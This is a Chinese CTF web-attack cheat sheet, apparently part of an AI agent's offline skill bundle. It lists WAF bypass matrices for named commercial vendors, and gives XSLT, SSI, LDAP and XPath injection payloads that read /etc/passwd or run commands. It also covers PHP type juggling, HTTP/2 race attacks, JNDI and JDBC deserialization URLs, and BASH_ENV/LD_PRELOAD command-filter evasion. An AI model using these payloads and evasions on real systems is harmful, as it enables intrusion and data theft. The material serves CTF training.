# Web 深度利用矩阵、WAF 指纹绕过与白盒审计速查

> 参考卡，不是流程：按题目证据取舍，可跳读，也可只取其中一段。

本页补齐 `references/web.md` 中未展开的高频 CTF Web 进阶矩阵：**13 厂商 WAF 指纹与单变量绕过、XSLT/SSI/LDAP/XPath 注入、HPP 差分、PHP 5/7/8 类型混淆、HTTP/2 单包竞争、JDK 8u191+ JNDI 与 JDBC 反序列化、Env-Var 命令绕过、未认证 SPA Stub 接口收割，以及 Java/PHP/Go/Python 白盒审计快路**。

---

## 1. WAF 指纹识别、单变量矩阵与 6 步升层（`ctfkit.py wafcheck`）

遇到 `400/403/429/JS 质询/超时` 时，**先跑 `wafcheck` 识别厂商与拦截类型**，避免盲改多变量或陷入 200-OK 误判：

```powershell
python -I <DSH_HOME>/local-bundles/dsh-guosai-preset\tools\ctfkit.py wafcheck `
  --status 403 --headers-file resp.hdr --body-file resp.html --block-count 1
```

- **覆盖 13 家厂商**：`cloudflare`、`akamai`、`imperva`、`f5_bigip`、`aws_waf`、`aliyun`、`tencent_waf`、`safedog`、`safeline`（雷池）、`qax_360`、`modsecurity`、`wallarm`、`sucuri`。
- **200-OK 防误报护栏**：`Access Denied`、`Blocked`、`Forbidden` 等通用拦截词**仅在 `status >= 300` 时生效**；`status == 200` 仅命中 `cf-chl-`、`challenge-platform`、`acw_sc__v2`、`_Incapsula_Resource`、`sl-challenge`、`safedog` 等强质询标记才判拦截。
- **高频单变量绕过矩阵（每次只改一个变量）**：
  - **Cloudflare / Akamai**：浏览器 TLS/JA3 指纹（`curl_cffi`/Playwright）→ HTTP/1.1↔HTTP/2 → DNS/证书历史找源站直连 + `Host` → carrier 转移 → 双编码/Unicode。
  - **阿里云 WAF**：POST body 前置 **>8192 字节**无害垃圾参数绕过检测上限 → HPP 重复参数 → `Content-Type` 切换（JSON↔multipart↔text/plain）/chunked → 限速 ≥3s/req。
  - **ModSecurity**：双 URL 编码或 `charset=ibm037` → HTTP 方法切换（PUT/PATCH/`X-HTTP-Method-Override`）→ chunked/multipart 边界 → `/*!50000...*/` 或 JSON `\u00xx`。
  - **SafeLine（雷池）/ Safedog（安全狗）**：HPP 重复键、MySQL 条件内联注释（`/*!50000select*/`）、空白替代（`%09`/`%0a`/`%0c`）、参数位置迁移（query→body→header→cookie）。
- **硬拦截升层规则**：同一路径连续被拦 **≥3 次**（`escalation_required: true`），停发重复 payload，按 6 步升层：
  `1.entry（换路径/API 版本/方法） → 2.protocol（H1/H2/chunked） → 3.origin/IP（直连源站+Host） → 4.carrier（query→form→JSON→multipart→cookie/header） → 5.timing（限速 >=3s/req） → 6.sibling-asset（转打相邻未防护接口）`。

---

## 2. XSLT / SSI / LDAP / XPath 注入矩阵

### 2.1 XSLT 注入
- **探针**：`<xsl:value-of select="system-property('xsl:vendor')"/>`（区分 `libxslt`/PHP、`Apache`/`Xalan`、`SAXON`、`Microsoft`/.NET）。
- **读文件**：`<xsl:copy-of select="document('/etc/passwd')"/>` 或 `document('file:///flag')`（亦可 SSRF 内网 HTTP）。
- **执行与写文件**：
  - PHP（启用 `registerPHPFunctions`）：`<xsl:value-of select="php:function('system','id')"/>`；
  - EXSLT 写文件：`<exsl:document href="/var/www/html/s.php" method="text">...</exsl:document>`；
  - Java Xalan：`xmlns:rt="http://xml.apache.org/xalan/java/java.lang.Runtime"` → `rt:exec(rt:getRuntime(),'id')`；
  - .NET：`msxsl:script` 内嵌 C#/JScript `System.Diagnostics.Process.Start`。

### 2.2 SSI / LDAP / XPath 注入
- **SSI（Server-Side Includes，`.shtml` 或解析层开启）**：
  - 探针：`<!--#echo var="DATE_LOCAL" -->`；
  - 读文件/RCE：`<!--#include virtual="/etc/passwd" -->`、`<!--#exec cmd="id" -->`。
- **LDAP 注入**：
  - 认证绕过：`*)(uid=*))(|(uid=*` 或 `admin)(&)`、`*)(objectClass=*`；
  - 盲注提取：逐字符探测 `(description=flag{a*)` 对比登录/查询布尔差异。
- **XPath 注入**：
  - 认证绕过：`' or '1'='1`、`' or 1=1 or ''='`；
  - 结构探测/盲注：`string-length(name(/*[1]))=4`、`substring(/*[1]/text(),1,1)='f'`、`count(//user)=2`。

---

## 3. HTTP 参数污染（HPP）差分矩阵与 JSON 重复键

当前端代理/WAF 与后端框架解析同名参数策略不一致时，用 `?id=1&id=<payload>` 绕过 WAF 校验或触发授权差异：

| 后端技术栈 | 同名参数取舍 | 常见利用方式 |
|---|---|---|
| PHP / Apache | **最后一个生效（last wins）** | WAF 查首个安全值 `?id=1&id=<payload>`，PHP 收后值 |
| Node.js Express | 变数组 `['1','<payload>']`（或配置覆盖） | 绕过字符串正则检查、触发类型混淆 |
| Python Flask (`request.args.get`) | **第一个生效（first wins）** | `get()` 取首、`getlist()` 取全 |
| Python Django (`GET.get`) | **最后一个生效（last wins）** | 代理取首、Django 取后 |
| Java Servlet / Tomcat / JSP | **第一个生效（first wins）** | `getParameter()` 取首、`getParameterValues()` 取全 |
| ASP.NET / IIS | **逗号拼接 `1,<payload>`** | 拼接拆分注入 |
| Go `net/http` | `FormValue()` **第一个生效**；`Form[k]` 切片 | 与上层 JSON/代理校验错位 |

- **JSON 重复键差异**：`{"role":"user","role":"admin"}`——Go/Python `json.loads`/JS `JSON.parse` 多取后者，部分网关/校验器取前者或报错跳过；配合 `Content-Type` 切换验证。

---

## 4. PHP 5/7/8 类型混淆（Type Juggling）差分表

| 表达式 | PHP 5/7 | PHP 8+ | 利用要点 |
|---|---|---|---|
| `0 == "abc"` | **`true`** | **`false`** | PHP 8 改写非数字串比较规则；老代码仍受影响 |
| `0 == "0e1234"` | `true` | `true` | 科学计数法松散比较依然成立 |
| `"0e123" == "0e456"` | `true` | `true` | 魔法哈希碰撞（`md5`/`sha1`/`sha256`） |
| `strcmp([], "secret") == 0` | `NULL == 0` → `true` | TypeError | 传数组 `pw[]=a` 使函数返回 `NULL` |
| `md5([]) == sha1([])` | `NULL == NULL` → `true` | TypeError | 同上（注意版本与 `@` 抑制） |
| `in_array("0", [true, "admin"])` | `true` | `true` | 第三参数未设 `strict=true` 时松散匹配 |
| JSON `{"token": 0}` | `0 == "secret_hash"` → `true` | 仅对数字串为真 | 用 `true`（`true == "任意非空串"` 在 PHP 5/7/8 均成立！） |

- **常用 `0e` 魔法哈希**：`md5("240610708")` = `0e462097431906509019562988736854`；`md5("QNKCDZO")` = `0e830400451993494058024219903391`；`sha1("aaroZmOk")` = `0e66507019969427134894567494305185566735`；双层 `md5(md5($x))` 碰撞与 HMAC 松散比较（`hash_hmac` 对比用 `==` 而非 `hash_equals`）优先查本地 `ctfkit.py kb search "type-juggling"`。

---

## 5. 并发竞争条件（HTTP/2 Single-Packet & HTTP/1.1 Last-Byte Sync）

优惠券、余额、注册唯一性、文件落地竞争的核心是**消除网络抖动**：

- **HTTP/1.1 Last-Byte Sync**：并发开 N 条 TCP/TLS 连接，先发送完整请求（**扣留最后一个字节**），待全部就绪后再同一时刻 `sendall(last_byte)`。
- **HTTP/2 单包攻击（Single-Packet Attack）**：利用 H2 多路复用，在同一条 TCP 连接内把 N 个流的 `HEADERS` + 除去末字节的 `DATA` 预发，最后将 N 个带 `END_STREAM` 的末帧打包进**同一个 TCP 包**发出，将服务端执行到达差压缩至微秒级（优于普通多线程）。
- **验证口径**：竞争前后同时读余额/订单/对象计数，并确保可重复触发；`smuggling_probe.py` 与 Python `h2` / `socket` 脚本均可本地实现。留意 Django `transaction.atomic()` 中“先检查后用 `F('money') - amount` 原子扣减”的经典缺陷：并发读到同一旧值通过校验后，数据库端原子减法不会互相覆盖，反而会把余额扣成负数。

---

## 6. Post-JDK 8u191 JNDI 绕过、JDBC 反序列化与内存马校验

- **JDK 8u191+ `trustURLCodebase=false` 绕过**：
  1. **LDAP 返回本地序列化 Gadget**：`javaSerializedData` 属性直接承载 `ysoserial` 链（无需远程 `class` 加载）；
  2. **Tomcat `BeanFactory` + `ELProcessor`**：利用本地 classpath 的 `org.apache.naming.factory.BeanFactory` 触发 `forceString` 调用 `javax.el.ELProcessor.eval()`；
  3. **Groovy / SnakeYAML / MLex / H2**：视目标依赖选择本地 `ObjectFactory` 工厂类。
- **JDBC URL 反序列化**：
  - MySQL `allowLoadLocalInfile=true`（任意读）或 `autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor`（5.1.x 链路经 `buildCollationMapping()` → `ResultSetImpl.getObject()` 触发 `ObjectInputStream.readObject()`）；
  - PostgreSQL `socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=http://...`；
  - H2 `INIT=RUNSCRIPT FROM '...'` / `CREATE ALIAS`（`readSettingsFromURL()` 调用 `StringUtils.arraySplit(';')` 会解析反斜杠 `\` 转义，单纯子串黑名单易被绕过）。
- **Java 原生反序列化常见代码坑**：若在 `ObjectInputStream.readObject()` **之后**才做 `if (obj instanceof SafeType)` 校验，gadget 会在校验前即触发执行。
- **Java Chains / 内存马 3 步载荷自检**：发包前依次校验 `1. 非空且长度合理` → `2. 原生序列化魔数 aced0005（或 Base64 rO0AB）` → `3. 先用无害 echo/DNS/延迟验证触发，再投递读取/内存马`。

---

## 7. PHP / Shell 环境变量 RCE 与过滤器绕过

当参数可控但命令字符受限，或可控制环境变量/调用 `mail()`/`putenv()`/`dash` 时：

- **环境变量注入**：
  - `BASH_ENV=/tmp/p` 或 `BASH_ENV='$(id)'`（非交互 `bash` 启动时读取执行）；
  - `ENV='$(id)' dash -i -c :`（`dash` 交互启动读取 `ENV`）；
  - `PROMPT_COMMAND` / `PS1`（交互 Shell）；`BASH_FUNC_x%%=() { id; }`（历史 Shellshock 类环境）；
  - `LD_PRELOAD=/tmp/evil.so`（配合 `mail()`/`error_log()`/`imagick` 等拉起外部进程绕过 `disable_functions`）。
- **经典过滤绕过**：
  - 关键字打散：`c$u`a`t`、`ca$@t`、`ca$*t`、`c'a't`、`c\at`；
  - 无字母/斜杠：八进制 `$(printf "\143\141\164")`、`${PATH:0:1}`、`<?=` 短标签与 `?>` 替代分号 `;`；
  - 空格替代：`${IFS}`、`$IFS$9`、`<`、`{cat,/flag}`。

---

## 8. 未认证 SPA Mock/Stub API 收割（无凭证前端侦察）

面对现代 Vue/React SPA，登录页之后往往藏着真实管理/调试 API，且**源码包里已经写好了全部调用路径**（思路来自 `ARTEX api-recon`）：

1. **静态收割**：拉取主 JS bundle 及 chunk/sourcemap，正则提取 `/api/`、`axios.`、`fetch(`、路由表与角色权限枚举；
2. **动态 Stub 展开**：用 Playwright 拦截登录/用户信息/菜单 bootstrap 接口，**返回伪造的 `{role:"admin", permissions:["*"], menus:[...]}`** 让前端 SPA 在浏览器里渲染出登录后的全部页面与路由，同时监听所有实际发出的后端请求（含参数结构、HTTP 方法与请求头），再把收获的真实端点拿去打越权/未授权/注入。

---

## 9. Java / PHP / Go / Python 白盒审计快路与国产组件

| 语言 / 栈 | 极速第一步 | 本地语料 / 工具指针 |
|---|---|---|
| Java / Spring / Shiro / MyBatis | 扫 `pom.xml`/`build.gradle`/JAR 依赖 CVE（安全基线速查：Fastjson ≥1.2.80、Shiro ≥1.8.0、Log4j2 ≥2.17.1、XStream >1.4.14；空白页留意 Actuator/`heapdump`）→ 查路由鉴权与 MyBatis `${}` | `python "<DSH_HOME>/offline-corpus\tools\java-vuln-scanner\scripts\scan_dependencies.py" <dir>`；`kb search "java-route" --source qq_skills` |
| PHP / ThinkPHP / Laravel / Yii | 搜路由、`unserialize`、`__destruct`、文件写入与框架版本号 | `kb search "thinkphp" --source qq_skills`；`poc "thinkphp"` |
| Go | 查 `os/exec`、`text/template`、路径拼接、SSR/SSRF、JWT 与鉴权中间件；留意 **`encoding/json` 对结构体字段大小写不敏感匹配**（`{"Role":"admin"}` 绕过小写键校验） | `kb search "go-vuln" --source offline_packs` |
| Python / Node (Vite) | Python 查 `pickle`/`yaml.load`/`eval`/SSTI/`subprocess(shell=True)`/pip GHSA；Node 开发态留意 Vite `CVE-2026-39363`（6.0–6.4.1 / 7.0–7.3.1 / 8.0–8.0.4，`--host` 下 WebSocket `Origin` 与 `fetchModule` 边界） | `kb search "vuln-patterns" --source offline_packs` |
| 国产高频组件/OA | ThinkPHP/Fastjson/Shiro/Nacos/Jeecg/RuoYi/泛微/用友/致远/金蝶/蓝凌/通达 | 按 **指纹 → `ctfkit.py cve` → `ctfkit.py poc` → `ctfkit.py nuclei`** 四步速查 |


## 附录：9 份专项中文 Web 深度手册（离线按需检索 `ookini-ctf-skills`）

以下深度手册已收录至离线语料库 `<DSH_HOME>/offline-corpus\packs\ookini-ctf-skills\`（通过 `ctfkit.py kb route "<关键词>"` 或 `ctfkit.py kb search "<关键词>" --source offline_packs` 毫秒级按需读取，不占常驻上下文）：

| 漏洞域 | 离线手册路径（相对 `ookini-ctf-skills/ctf-web/skills/`） | 体积 | 重点覆盖 |
|---|---|---|---|
| 反序列化 | `ctf-web-deserialize/SKILL.md` | ~31 KB | PHP POP 链 / `phar://` / Session 反序列化 / Java/Python |
| 文件包含 | `ctf-web-lfi/SKILL.md` | ~42 KB | `php://filter` 链、日志包含、Session 包含、穿越绕过 |
| 命令执行 | `ctf-web-rce/SKILL.md` | ~48 KB | 分隔符矩阵、无回显外带、空格/关键字绕过、无字母数字 RCE |
| SQL 注入 | `ctf-web-sqli/SKILL.md` | ~10 KB | 联合/报错/布尔/时间盲注、堆叠注入、WAF 绕过 |
| SSRF | `ctf-web-ssrf/SKILL.md` | ~42 KB | `file://` / `dict://` / `gopher://` / IP 归一化与重定向绕过 |
| 模板注入 | `ctf-web-ssti/SKILL.md` | ~37 KB | Jinja2 / Twig / Freemarker / Smarty / Velocity 变种 |
| 文件上传 | `ctf-web-upload/SKILL.md` | ~36 KB | 前端/MIME/双扩展/`.htaccess`/`.user.ini`/图片马/竞争条件 |
| XSS | `ctf-web-xss/SKILL.md` | ~23 KB | 反射/存储/DOM XSS、CSP 绕过与编码变异 |
| XXE | `ctf-web-xxe/SKILL.md` | ~39 KB | 有回显/盲 XXE、外部 DTD 外带、Expect/Phar 联动 |
